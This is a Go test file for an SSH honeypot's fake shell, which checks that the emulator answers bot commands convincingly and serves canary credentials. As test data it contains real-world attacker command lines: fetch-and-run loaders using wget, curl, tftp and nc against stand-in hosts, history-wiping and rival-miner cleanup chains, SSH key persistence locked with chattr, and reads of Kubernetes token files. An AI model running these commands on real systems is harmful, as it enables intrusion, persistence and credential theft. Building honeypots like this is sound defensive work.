package shell

import (
	"strings"
	"testing"

	"ssh-honeypot/internal/canary"
)

func TestRouterShellEscapeCommands(t *testing.T) {
	p := personas[0]
	for _, cmd := range []string{"start", "config terminal", "system", "linuxshell", "shell"} {
		got := EmulateCommand(cmd, "bot", "box", p)
		if !strings.Contains(got, "command not found") {
			t.Errorf("%q = %q", cmd, got)
		}
	}
	if got := EmulateCommand("enable", "bot", "box", p); !strings.Contains(got, "enable .") {
		t.Errorf("enable = %q", got)
	}
	for _, cmd := range []string{"sh", "su"} {
		if got := EmulateCommand(cmd, "bot", "box", p); got != "" {
			t.Errorf("%q = %q", cmd, got)
		}
	}
}

func TestCleanupCommandBehavior(t *testing.T) {
	p := personas[0]
	s := NewSession("bot", "box", p)
	out := s.Emulate(`crontab -r ; chattr -iae /var/tmp/Documents/.diicot ; pkill java ; killall java ; killall cache ; cd /var/tmp && chmod +x payload && ./payload >/dev/null 2>&1 & disown ; history -c ; rm -rf .bash_history ~/.bash_history`)
	if strings.Contains(out, "chattr:") || strings.Contains(out, "no process found") || strings.Contains(out, "command not found") {
		t.Errorf("cleanup command = %q", out)
	}
	if _, ok := s.Processes["java"]; ok {
		t.Errorf("java process was not killed: %v", s.Processes)
	}
	if s.Cwd != "/var/tmp" {
		t.Errorf("cleanup cwd = %q", s.Cwd)
	}
	hist := s.Emulate("cat ~/.bash_history")
	if strings.Contains(hist, "ls -la") || !strings.Contains(hist, "No such file") {
		t.Errorf("cleared history = %q", hist)
	}
	if got := s.Emulate("chattr -iae ~/.ssh/authorized_keys"); got != "" {
		t.Errorf("chattr existing file = %q", got)
	}
	if got := s.Emulate("chattr -iae /var/tmp/missing"); !strings.Contains(got, "No such file or directory while trying to stat /var/tmp/missing") {
		t.Errorf("chattr missing file = %q", got)
	}
	if got := s.Emulate("killall missingproc"); !strings.Contains(got, "missingproc: no process found") {
		t.Errorf("killall missing process = %q", got)
	}

	host := NewSession("bot", "box", p)
	longCleanup := `crontab -r ; chattr -iae ~/.ssh/authorized_keys >/dev/null 2>&1 ; rm -rf /dev/shm/.x /dev/shm/rete* /var/tmp/payload /tmp/.diicot /tmp/kuak ; chattr -iae /var/tmp/Documents/.diicot ; chattr -iae /var/tmp/.update-logs/History ; chattr -iae /var/tmp/.update-logs/Update ; rm -rf /var/tmp/.update-logs /var/tmp/Documents ; mkdir /var/tmp/Documents > /dev/null 2>&1 ; pkill Opera ; rm -rf /var/tmp/Documents /var/tmp/.update-logs ; rm -rf xmrig .diicot .black Opera ; rm -rf .black xmrig.1 ; pkill cnrig ; pkill java ; killall java ; pkill xmrig ; killall cnrig ; killall xmrig ; history -c ; rm -rf .bash_history ~/.bash_history`
	if got := host.Emulate(longCleanup); got != "" {
		t.Errorf("long cleanup = %q", got)
	}
	for _, path := range []string{"/var/tmp/Documents/.diicot", "/var/tmp/.update-logs/History", "/var/tmp/.update-logs/Update"} {
		if _, ok := host.ReadFile(path); ok {
			t.Errorf("rival artifact still present: %s", path)
		}
	}
	for _, name := range []string{"java", "cnrig", "xmrig", "Opera"} {
		if _, ok := host.Processes[name]; ok {
			t.Errorf("rival process still present: %s", name)
		}
	}
}

func TestEmulateCommand(t *testing.T) {
	p := personas[0]
	cases := []struct {
		line, user, hostname, want string
	}{
		{"whoami", "bot", "box", "bot\n"},
		{"uname -m", "bot", "box", "x86_64\n"},
		{"uname", "bot", "box", "Linux\n"},
		{"hostname", "bot", "box", "box\n"},
		{"cat /etc/hostname", "bot", "box", "box\n"},
		{"echo ARCH:; cat /dev/null > /tmp/x", "bot", "box", "ARCH:x86_64\n"},
		{"cd /tmp; pwd", "bot", "box", "/tmp\n"},
		{"nproc", "bot", "box", "4\n"},
		{"unknowncmd", "bot", "box", "bash: unknowncmd: command not found\n"},
		{`echo -e "\x6F\x6B"`, "bot", "box", "ok\n"},
		{"echo > /var/.b && sh /var/.b", "bot", "box", ""},
		{"uname -m | awk '{printf $1}'", "bot", "box", "x86_64"},
		{"cat /etc/os-release | grep PRETTY_NAME", "bot", "box", `PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"` + "\n"},
		{"echo aGVsbG8= | base64 -d", "bot", "box", "hello"},
		{"id", "root", "box", "uid=0(root) gid=0(root) groups=0(root)\n"},
		{"pwd", "root", "box", "/root\n"},
	}
	for _, tc := range cases {
		if got := EmulateCommand(tc.line, tc.user, tc.hostname, p); got != tc.want {
			t.Errorf("EmulateCommand(%q) = %q, want %q", tc.line, got, tc.want)
		}
	}

	if got := EmulateCommand("uname -a", "bot", "box", p); !strings.Contains(got, "box") || !strings.Contains(got, p.KernelRelease) {
		t.Errorf("uname -a = %q", got)
	}
	if got := EmulateCommand("uname -s -v -n -r -m", "bot", "box", p); !strings.Contains(got, "Linux box") || !strings.Contains(got, p.Arch) {
		t.Errorf("uname multi = %q", got)
	}
	if got := EmulateCommand("cat /etc/os-release", "bot", "box", p); !strings.Contains(got, `PRETTY_NAME="Debian GNU/Linux 12`) {
		t.Errorf("os-release = %q", got)
	}
	if got := EmulateCommand("systemd-detect-virt", "bot", "box", p); got != "kvm\n" {
		t.Errorf("virt = %q", got)
	}
	if got := EmulateCommand("wget http://evil.example.com/a.sh", "bot", "box", p); got == "" {
		t.Error("wget produced no output")
	}
	if got := EmulateCommand("echo hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("echo = %q", got)
	}
	nvidia := personas[3]
	if got := EmulateCommand("nvidia-smi -q | grep 'Product Name' | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9,$10,$11}'", "bot", "box", nvidia); !strings.Contains(got, "A100-SXM4-80GB") {
		t.Errorf("nvidia pipeline = %q", got)
	}
	if got := EmulateCommand("nvidia-smi", "bot", "box", p); !strings.Contains(got, "Product Name") || strings.Contains(got, "command not found") {
		t.Errorf("nvidia-smi on gpu persona = %q", got)
	}
	noGPU := Persona{Name: "nogpu"}
	if got := EmulateCommand("nvidia-smi", "bot", "box", noGPU); !strings.Contains(got, "command not found") {
		t.Errorf("nvidia-smi on no-gpu persona = %q", got)
	}
	if got := EmulateCommand("lspci | egrep VGA", "bot", "box", p); !strings.Contains(got, "VGA compatible controller") {
		t.Errorf("lspci grep = %q", got)
	}
	if got := EmulateCommand(`echo 'ubnt' | sudo -S sh -c 'cd /tmp; echo ok'`, "bot", "box", p); got != "ok\n" {
		t.Errorf("sudo sh -c = %q", got)
	}
	if got := EmulateCommand("printf '%s\\n' hello", "bot", "box", p); got != "hello\n" {
		t.Errorf("printf = %q", got)
	}
	if got := EmulateCommand("cat /etc/passwd | grep root | cut -d: -f1", "bot", "box", p); got != "root\n" {
		t.Errorf("passwd pipeline = %q", got)
	}
	if got := EmulateCommand("echo AAAA | wc -c", "bot", "box", p); got != "5\n" {
		t.Errorf("wc = %q", got)
	}
	if got := EmulateCommand("cat /bin/ls", "bot", "box", p); !strings.HasPrefix(got, "\x7fELF") || strings.Contains(got, "No such file") {
		t.Errorf("cat /bin/ls = %q", got)
	}
	if got := EmulateCommand("file /bin/ls", "bot", "box", p); !strings.Contains(got, "ELF 64-bit") {
		t.Errorf("file /bin/ls = %q", got)
	}
	if got := EmulateCommand("dd bs=52 count=1 if=/bin/ls", "bot", "box", p); !strings.HasPrefix(got, "\x7fELF") || !strings.Contains(got, "1+0 records out") {
		t.Errorf("dd /bin/ls = %q", got)
	}
	if got := EmulateCommand(`hexdump -e '16/1 "%c"' -n 52 /bin/ls`, "bot", "box", p); len(got) != 52 || !strings.HasPrefix(got, "\x7fELF") {
		t.Errorf("hexdump = len %d %q", len(got), got)
	}
	if got := EmulateCommand("/bin/busybox wget", "bot", "box", p); strings.Contains(got, "command not found") || !strings.Contains(got, "missing URL") {
		t.Errorf("busybox wget no url = %q", got)
	}
	if got := EmulateCommand("cat /bin/ls|more", "bot", "box", p); !strings.HasPrefix(got, "\x7fELF") {
		t.Errorf("cat more = %q", got)
	}
	if got := EmulateCommand("readlink -f /proc/1234/exe", "bot", "box", p); got != "/usr/bin/python3\n" {
		t.Errorf("readlink = %q", got)
	}
	if got := EmulateCommand("pidof cache", "bot", "box", p); got != "1234\n" {
		t.Errorf("pidof = %q", got)
	}
	longCleanup := `crontab -r ; rm -rf /tmp/* ; ps aux | awk '$3 > 40.0 {print $2}' | while read pid; do readlink -f /proc/$pid/exe 2>/dev/null | xargs rm -f 2>/dev/null; kill -9 $pid 2>/dev/null; done`
	if got := EmulateCommand(longCleanup, "bot", "box", p); strings.Contains(got, "command not found") || strings.Contains(got, "No such file") {
		t.Errorf("cleanup command = %q", got)
	}
	if got := EmulateCommand("dd bs=52 count=1 if=/bin/ls || /bin/busybox cat /bin/ls || while read i; do printf $i; done < /bin/ls", "bot", "box", p); strings.Contains(got, "command not found") || !strings.HasPrefix(got, "\x7fELF") {
		t.Errorf("dd fallback chain = %q", got)
	}
	subshell := `(uname; uname -m; cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9}'; free -m | grep Mem | awk '{print $2,$3,$4,$5,$6,$7}'; cat /proc/cpuinfo | grep model | grep name | wc -l) | tr '\n' ' '`
	if got := EmulateCommand(subshell, "bot", "box", p); strings.Contains(got, "command not found") || !strings.Contains(got, "x86_64") || strings.Contains(got, "\n") {
		t.Errorf("subshell pipeline = %q", got)
	}
	if got := EmulateCommand(`lscpu | egrep "Model name:" | cut -d ' ' -f 14-`, "bot", "box", p); !strings.Contains(got, p.CPUModel) || strings.TrimSpace(got) == "Model" {
		t.Errorf("lscpu cut = %q", got)
	}
	if got := EmulateCommand(`nvidia-smi -q | grep "Product Name" | wc -l | head -c 1`, "bot", "box", noGPU); got != "0" {
		t.Errorf("nvidia non-gpu check = %q", got)
	}
	if got := EmulateCommand(`nvidia-smi -q | grep "Product Name"`, "bot", "box", nvidia); !strings.Contains(got, "Product Name") || !strings.Contains(got, "A100-SXM4-80GB") {
		t.Errorf("nvidia product name = %q", got)
	}
	if got := EmulateCommand(`nvidia-smi -q | grep "Product Name" | awk '{print $4, $5, $6, $7, $8, $9, $10, $11}' | grep . -c`, "bot", "box", nvidia); strings.TrimSpace(got) != "2" {
		t.Errorf("nvidia product count = %q", got)
	}
	if got := EmulateCommand("nvidia-smi -L", "bot", "box", nvidia); strings.Count(got, "GPU ") != 2 {
		t.Errorf("nvidia list = %q", got)
	}
	if got := EmulateCommand(`lspci | egrep VGA | grep Radeon | wc -l | head -c 1`, "bot", "box", p); got != "1" {
		t.Errorf("radeon detection = %q", got)
	}
	if got := EmulateCommand(`lspci | egrep VGA | grep -c NVIDIA`, "bot", "box", nvidia); strings.TrimSpace(got) != "1" {
		t.Errorf("nvidia lspci detection = %q", got)
	}
	if got := EmulateCommand(`lspci | egrep VGA && lspci | grep 3D`, "bot", "box", nvidia); !strings.Contains(got, "NVIDIA Corporation A100-SXM4-80GB") || strings.Contains(got, "NVIDIA Corporation NVIDIA") {
		t.Errorf("nvidia lspci line = %q", got)
	}
	if got := EmulateCommand(`lspci | grep "3D controller" | cut -f5- -d ' '`, "bot", "box", nvidia); strings.TrimSpace(got) == "" || !strings.Contains(got, "A100-SXM4-80GB") {
		t.Errorf("nvidia 3D controller = %q", got)
	}
	if got := EmulateCommand(`lspci | grep VGA -c`, "bot", "box", nvidia); strings.TrimSpace(got) != "2" {
		t.Errorf("nvidia VGA count = %q", got)
	}
	if got := EmulateCommand("uptime", "bot", "box", p); !strings.Contains(got, "up 1428 days") || strings.Contains(got, "2 days") {
		t.Errorf("uptime = %q", got)
	}
	if got := EmulateCommand("uptime -p", "bot", "box", p); !strings.HasPrefix(got, "up 3 years") {
		t.Errorf("uptime -p = %q", got)
	}
	if got := EmulateCommand("wc -l < /etc/passwd", "bot", "box", p); got == "" || strings.Contains(got, "command not found") {
		t.Errorf("wc stdin redirect = %q", got)
	} else if n := strings.TrimSpace(got); n == "" || n[0] < '1' || n[0] > '9' {
		t.Errorf("wc stdin count = %q", got)
	}
	if got := EmulateCommand("wc -l /etc/passwd", "bot", "box", p); !strings.Contains(got, "/etc/passwd") || strings.Contains(got, "command not found") {
		t.Errorf("wc file = %q", got)
	}
	if got := EmulateCommand("date +%s", "bot", "box", p); len(strings.TrimSpace(got)) < 10 || got[0] < '1' || got[0] > '9' {
		t.Errorf("date +%%s = %q", got)
	}
}

type fakeDownloader struct {
	calls     int
	remoteIP  string
	rawURL    string
	suggested string
	source    string
	content   []byte
	size      int64
}

func (f *fakeDownloader) Download(remoteIP, rawURL, suggestedName, source string) ([]byte, int64, error) {
	f.calls++
	f.remoteIP = remoteIP
	f.rawURL = rawURL
	f.suggested = suggestedName
	f.source = source
	return f.content, f.size, nil
}

func TestSessionDownloaderHook(t *testing.T) {
	s := NewSession("bot", "box", personas[0])
	dl := &fakeDownloader{content: []byte("\x7fELFreal-payload-preview"), size: 12345}
	s.RemoteIP = "203.0.113.7"
	s.Downloader = dl
	out := s.Emulate("wget http://203.0.113.9:60430/i -O /tmp/x")
	if dl.calls != 1 || dl.remoteIP != "203.0.113.7" || dl.rawURL != "http://203.0.113.9:60430/i" || dl.suggested != "/tmp/x" || dl.source != "wget" {
		t.Fatalf("download call = %+v", dl)
	}
	if !strings.Contains(out, "Length: 12345") {
		t.Fatalf("wget output = %q", out)
	}
	if got := s.Emulate("cat /tmp/x"); got != "\x7fELFreal-payload-preview" {
		t.Fatalf("virtual downloaded file = %q", got)
	}
	if got := s.Emulate("wget -qO- http://203.0.113.9:60430/j"); got != "\x7fELFreal-payload-preview" {
		t.Fatalf("wget -qO- output = %q", got)
	}
	if dl.calls != 2 || dl.suggested != "j" || dl.source != "wget" {
		t.Fatalf("combined wget flags call = %+v", dl)
	}
	if got := s.Emulate("curl -sS -O http://203.0.113.9:60430/k"); got != "" {
		t.Fatalf("curl quiet output = %q", got)
	}
	if dl.calls != 3 || dl.suggested != "k" || dl.source != "curl" {
		t.Fatalf("curl call = %+v", dl)
	}
	if got := s.Emulate("cat k"); got != "\x7fELFreal-payload-preview" {
		t.Fatalf("curl virtual file = %q", got)
	}
}

func TestSessionVirtualFSAndState(t *testing.T) {
	s := NewSession("root", "box", personas[0])
	steps := []struct{ line, want string }{
		{"cd /tmp; pwd", "/tmp\n"},
		{"echo hello > /tmp/x; cat /tmp/x", "hello\n"},
		{"echo world >> /tmp/x; cat /tmp/x", "hello\nworld\n"},
		{"export FOO=bar; echo $FOO", "bar\n"},
		{"false && echo no || echo yes", "yes\n"},
		{"unknowncmd && echo no", "bash: unknowncmd: command not found\n"},
		{"test -f /tmp/x && echo exists", "exists\n"},
		{"mkdir /tmp/d; test -d /tmp/d && echo dir", "dir\n"},
		{"wget -q http://evil.example.com/a.sh -O /tmp/a.sh; sh /tmp/a.sh; cat /tmp/a.sh", "#!/bin/sh\nexit 0\n"},
		{"ls /tmp | grep a.sh", "a.sh\n"},
		{"echo ok 2>/dev/null", "ok\n"},
		{"echo ok 2>&1", "ok\n"},
		{"echo ok 1>/tmp/out 2>/dev/null; cat /tmp/out", "ok\n"},
		{"while true; do echo loop; sleep 1; done", "loop\n"},
		{"while false; do echo no; done", ""},
		{"if test -d /tmp; then echo yes; else echo no; fi", "yes\n"},
		{"if test -f /tmp/nope; then echo yes; else echo no; fi", "no\n"},
		{"for i in 1 2 3; do echo $i; done", "1\n"},
		{"echo ok || while read i; do echo no; done", "ok\n"},
		{"start", "bash: start: command not found\n"},
		{"config terminal", "bash: config: command not found\n"},
		{"su", ""},
		{"crontab -r", ""},
		{"echo aGVsbG8= | base64 -d > /tmp/dec; cat /tmp/dec", "hello"},
		{"cp /tmp/dec /tmp/copy; rm /tmp/dec; ls /tmp | grep copy", "copy\n"},
		{"echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyMockKeyMockKeyMockKeyMockKeyMockKeyMockKey op@x' >> ~/.ssh/authorized_keys; cat ~/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyMockKeyMockKeyMockKeyMockKeyMockKeyMockKey op@x\n"},
	}
	if got := s.Emulate("dd if=/dev/zero of=/tmp/dd bs=1K count=4"); !strings.Contains(got, "4+0 records out") {
		t.Fatalf("dd create = %q", got)
	}
	if got := s.Emulate("test -f /tmp/dd && echo dd-ok"); got != "dd-ok\n" {
		t.Fatalf("dd file = %q", got)
	}
	if got := s.Emulate(">/var/run/.x && test -f /var/run/.x && echo empty-ok"); got != "empty-ok\n" {
		t.Fatalf("empty redirect file = %q", got)
	}
	s.WriteFile("/tmp/payload", "\x7fELF\x02\x01\x01\x00payload\x00binary", false)
	if got := s.Emulate("chmod +x /tmp/payload; nohup /tmp/payload 1 2 3 &"); got != "" {
		t.Fatalf("binary payload exec = %q", got)
	}
	if got := s.Emulate("cp /bin/ls /tmp/ls2; test -f /tmp/ls2 && echo copied"); got != "copied\n" {
		t.Fatalf("cp builtin binary = %q", got)
	}
	if got := s.Emulate("dd bs=4 count=1 if=/tmp/ls2 | head -c 4"); got != "\x7fELF" {
		t.Fatalf("copied binary magic = %q", got)
	}
	if got := s.Emulate("cd /tmp; rm -f i; wget http://203.0.113.9:55576/i; chmod 777 i || (cp /bin/ls ii; cat i>ii && rm i; cp ii i; rm ii); ./i; echo after"); !strings.Contains(got, "203.0.113.9:55576") || strings.Contains(got, ":80...") || strings.Contains(got, "command not found") || !strings.HasSuffix(got, "after\n") {
		t.Fatalf("wget exploit chain = %q", got)
	}
	if got := s.Emulate("cd /tmp; head -c 4 i"); got != "\x7fELF" {
		t.Fatalf("wget payload file = %q", got)
	}
	if got := s.Emulate("cd /tmp; rm -f j; curl -sS -O http://203.0.113.9:55577/j; test -f j && echo curl-saved"); got != "curl-saved\n" {
		t.Fatalf("curl remote name = %q", got)
	}
	for _, st := range steps {
		if got := s.Emulate(st.line); got != st.want {
			t.Errorf("Emulate(%q) = %q, want %q", st.line, got, st.want)
		}
	}
}

func TestSessionContainerPersona(t *testing.T) {
	var k8s Persona
	for _, p := range personas {
		if p.Container == "kube" {
			k8s = p
		}
	}
	if k8s.Name == "" {
		t.Fatal("no kube persona")
	}
	s := NewSession("root", "", k8s)
	if got := s.Emulate("hostname"); got != k8s.Hostname+"\n" {
		t.Fatalf("hostname = %q", got)
	}
	if got := s.Emulate("test -f /.dockerenv && echo yes"); got != "" {
		t.Fatalf("dockerenv = %q", got)
	}
	if got := s.Emulate("id"); strings.Contains(got, "docker") {
		t.Fatalf("id mentions docker: %q", got)
	}
	for _, p := range personas {
		if strings.Contains(strings.ToLower(p.Name+p.Hostname+p.Virt+p.GPUModel), "docker") {
			t.Fatalf("persona indicates docker: %+v", p)
		}
	}
	if got := s.Emulate("cat /proc/1/cgroup"); !strings.Contains(got, "kubepods") {
		t.Fatalf("cgroup = %q", got)
	}
	if got := s.Emulate("cat /run/secrets/kubernetes.io/serviceaccount/token"); !strings.HasPrefix(got, "eyJhbGci") {
		t.Fatalf("token = %q", got)
	}
	if got := s.Emulate("cat /run/secrets/kubernetes.io/serviceaccount/namespace"); got != "default\n" {
		t.Fatalf("namespace = %q", got)
	}
}

func TestShellProbeSemantics(t *testing.T) {
	p := personas[0]
	s := NewSession("deploy", p.Hostname, p)
	cases := []struct{ line, want string }{
		{`sh -c 'printf "\n%s|%s\n" "math" "$((529*299+88))"'`, "\nmath|158259\n"},
		{`sh -c 'printf "\n%s|%s\n" "pid" "$$"'`, "\npid|1402\n"},
		{`sh -c 'set -- arg1 arg2; printf "\n%s|%s\n" "pos" "$#|$1|$2"'`, "\npos|2|arg1|arg2\n"},
		{`sh -c 'f_test() { printf "\n%s|%s\n" "func" "$1|$#"; }; f_test value'`, "\nfunc|value|1\n"},
		{`sh -c 'f_check_4060ed4df8cd41b377afb72b30829000() { printf '"'"'\n%s|%s\n'"'"' '"'"'check_4060ed4df8cd41b377afb72b30829000_small_function'"'"' "$1|$#"; }; f_check_4060ed4df8cd41b377afb72b30829000 '"'"'check_4060ed4df8cd41b377afb72b30829000_function_value'"'"''`, "\ncheck_4060ed4df8cd41b377afb72b30829000_small_function|check_4060ed4df8cd41b377afb72b30829000_function_value|1\n"},
	}
	for _, tc := range cases {
		if got := s.Emulate(tc.line); got != tc.want {
			t.Errorf("Emulate(%q) = %q, want %q", tc.line, got, tc.want)
		}
	}
}

func TestBotLoaderSimulation(t *testing.T) {
	p := personas[0]
	s := NewSession("root", p.Hostname, p)
	if got := s.Emulate("cat /tmp/.botid"); !strings.Contains(got, "No such file") {
		t.Fatalf("initial botid = %q", got)
	}
	if got := s.Emulate("echo QZ7X"); got != "QZ7X\n" {
		t.Fatalf("echo = %q", got)
	}
	if got := s.Emulate("uname -m"); got != "x86_64\n" {
		t.Fatalf("uname = %q", got)
	}
	if got := s.Emulate(`/tmp/b`); !strings.Contains(got, "No such file or directory") {
		t.Fatalf("missing binary = %q", got)
	}
	if got := s.Emulate("chmod +x /tmp/b"); !strings.Contains(got, "No such file or directory") {
		t.Fatalf("chmod missing binary = %q", got)
	}
	if got := s.Emulate("cat /tmp/.botid"); !strings.Contains(got, "No such file") {
		t.Fatalf("botid created before payload ran: %q", got)
	}
	if got := s.Emulate("busybox tftp -g -r bot_amd64.u -l /tmp/b.1835379.67296 196.251.102.78"); got != "" {
		t.Fatalf("tftp = %q", got)
	}
	if _, ok := s.ReadFile("/tmp/b.1835379.67296"); !ok {
		t.Fatal("tftp did not create payload file")
	}
	if got := s.Emulate("chmod +x /tmp/b.1835379.67296"); got != "" {
		t.Fatalf("chmod = %q", got)
	}
	if got := s.Emulate("/tmp/b.1835379.67296"); got != "" {
		t.Fatalf("payload run = %q", got)
	}
	if got := s.Emulate("cat /tmp/.botid"); got != simulatedBotID+"\n" {
		t.Fatalf("botid = %q", got)
	}
	if got := s.Emulate("cat /tmp/.botpid"); got != simulatedBotPID+"\n" {
		t.Fatalf("botpid = %q", got)
	}

	for _, tc := range []struct {
		name string
		cmds []string
	}{
		{"wget", []string{`busybox wget -q -T 25 -O /tmp/b.2001 http://198.51.100.10:443/bot_amd64.u`, `chmod +x /tmp/b.2001`, `/tmp/b.2001`}},
		{"nc", []string{`busybox nc 198.51.100.10 31350 > /tmp/b.2002`, `chmod +x /tmp/b.2002`, `/tmp/b.2002`}},
		{"gunzip", []string{`busybox wget -q -T 25 -O /tmp/b.2003.gz http://198.51.100.10:443/bot_amd64.gz`, `gunzip -c /tmp/b.2003.gz > /tmp/b.2003`, `chmod +x /tmp/b.2003`, `/tmp/b.2003`}},
	} {
		sub := NewSession("root", p.Hostname, p)
		for _, cmd := range tc.cmds {
			sub.Emulate(cmd)
		}
		if got := sub.Emulate("cat /tmp/.botid"); got != simulatedBotID+"\n" {
			t.Errorf("%s botid = %q", tc.name, got)
		}
	}
}

func TestShellBehaviorProbeSimulation(t *testing.T) {
	s := NewSession("root", "box", personas[0])
	probe := "export PATH=$PATH\nfilter_output=$( echo '===SHELL_BEHAVIOR==='; echo '===DONE===' )\necho \"UNAME:x\"\necho \"FILTER:$filter_output\""
	got := s.Emulate(probe)
	for _, want := range []string{
		"UNAME:Linux box",
		"ARCH:x86_64",
		"FILTER:===SHELL_BEHAVIOR===\npath_err=bash: line 1: ./xxxxxx: No such file or directory\ncmd_err=bash: line 1: xxxxxx: command not found\nexecute_err=xxxxxx\n===DONE===\n",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("shell behavior probe missing %q in %q", want, got)
		}
	}
	if strings.Contains(got, "command not found\nbash:") || strings.Contains(got, "FILTER:$(") {
		t.Fatalf("shell behavior probe leaked parser errors: %q", got)
	}
}

func TestShellCommentsIgnored(t *testing.T) {
	p := personas[0]
	s := NewSession("root", p.Hostname, p)
	if got := s.Emulate("echo RH_OUT; #"); got != "RH_OUT\n" {
		t.Fatalf("trailing comment = %q", got)
	}
	if got := s.Emulate("echo 'x # y' # trailing"); got != "x # y\n" {
		t.Fatalf("quoted hash = %q", got)
	}
	if got := s.Emulate("echo ${#HOME}"); strings.Contains(got, "command not found") {
		t.Fatalf("parameter length = %q", got)
	}
	s.Files["/tmp/install.sh"] = "#!/usr/bin/env bash\n# banner comment\necho ready\n"
	if got := s.Emulate("bash /tmp/install.sh"); got != "ready\n" {
		t.Fatalf("script comments = %q", got)
	}
}

func TestKubeconfigCanaryInShell(t *testing.T) {
	t.Setenv("HONEYPOT_PUBLIC_HOST", "185.210.153.154")
	p := personas[0]
	s := NewSession("root", p.Hostname, p)
	for _, file := range []string{"/root/.kube/config", "/etc/kubernetes/admin.conf"} {
		got := s.Emulate("cat " + file)
		if !strings.Contains(got, "server: https://185.210.153.154:6443") || !strings.Contains(got, "token: "+canary.KubernetesToken) {
			t.Fatalf("cat %s = %q", file, got)
		}
	}
	var k8s Persona
	for _, p := range personas {
		if p.Container == "kube" {
			k8s = p
		}
	}
	ks := NewSession("root", "", k8s)
	if got := ks.Emulate("cat /run/secrets/kubernetes.io/serviceaccount/token"); got != canary.KubernetesToken+"\n" {
		t.Fatalf("serviceaccount token = %q", got)
	}
	for _, check := range []struct{ file, want string }{
		{"/root/.docker/config.json", "185.210.153.154:2375"},
		{"/root/.netrc", "a7f3c9e21b6d48f0c5a2e9b7d4f1a8c3"},
		{"/root/.git-credentials", "http://admin:a7f3c9e21b6d48f0c5a2e9b7d4f1a8c3@185.210.153.154:8080/"},
		{"/root/.config/litellm/config.yaml", "http://185.210.153.154:4000/v1"},
		{"/etc/etcd/etcd.conf", "root:" + canary.EtcdToken},
	} {
		if got := s.Files[check.file]; !strings.Contains(got, check.want) {
			t.Fatalf("%s = %q, want %q", check.file, got, check.want)
		}
	}
	if out := s.Emulate("ls -la /root"); !strings.Contains(out, ".docker") || !strings.Contains(out, ".netrc") || !strings.Contains(out, ".config") {
		t.Fatalf("home ls = %q", out)
	}
	if s.Env["DOCKER_HOST"] != "tcp://185.210.153.154:2375" || s.Env["ETCDCTL_USER"] != "root:"+canary.EtcdToken || s.Env["LITELLM_BASE_URL"] != "http://185.210.153.154:4000" {
		t.Fatalf("canary env = %+v", s.Env)
	}
}

func TestSSHPersistenceSession(t *testing.T) {
	p := personas[0]
	s := NewSession("rpc", p.Hostname, p)
	if got := s.Emulate("which apt"); got != "/usr/bin/apt\n" {
		t.Fatalf("which apt = %q", got)
	}
	if got := s.Emulate("eval echo ~rpc"); got != "/home/rpc\n" {
		t.Fatalf("eval tilde = %q", got)
	}
	if got := s.Emulate("cd ~; chattr -ia .ssh; lockr -ia .ssh"); got != "" {
		t.Fatalf("chattr .ssh = %q", got)
	}
	if got := s.Emulate("stat -c %Y /home/rpc/.ssh/authorized_keys 2>/dev/null || echo ''"); strings.Contains(got, "stat:") || strings.TrimSpace(got) == "" {
		t.Fatalf("stat authorized_keys = %q", got)
	}
	if got := s.Emulate("chattr -i -a -A -D -d -S -s -u /home/rpc/.ssh/authorized_keys"); got != "" {
		t.Fatalf("chattr authorized_keys = %q", got)
	}
	if got := s.Emulate("mkdir -p /home/rpc/.ssh; chmod 700 /home/rpc/.ssh; touch /home/rpc/.ssh/authorized_keys"); got != "" {
		t.Fatalf("prepare .ssh = %q", got)
	}
	key := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey operator@host"
	if got := s.Emulate("echo '" + key + "' >> /home/rpc/.ssh/authorized_keys"); got != "" {
		t.Fatalf("append key = %q", got)
	}
	if got := s.Emulate("cat /home/rpc/.ssh/authorized_keys"); !strings.Contains(got, key) {
		t.Fatalf("authorized_keys = %q", got)
	}
	if got := s.Emulate("chmod 600 /home/rpc/.ssh/authorized_keys; chown rpc:rpc /home/rpc/.ssh/authorized_keys"); got != "" {
		t.Fatalf("chmod/chown = %q", got)
	}
	if got := s.Emulate("chattr +i +a +A +D +d +S +s +u /home/rpc/.ssh/authorized_keys"); got != "" {
		t.Fatalf("chattr +i = %q", got)
	}
	if got := s.Emulate("touch -d @1797743987 /home/rpc/.ssh/authorized_keys"); got != "" {
		t.Fatalf("touch -d = %q", got)
	}
}
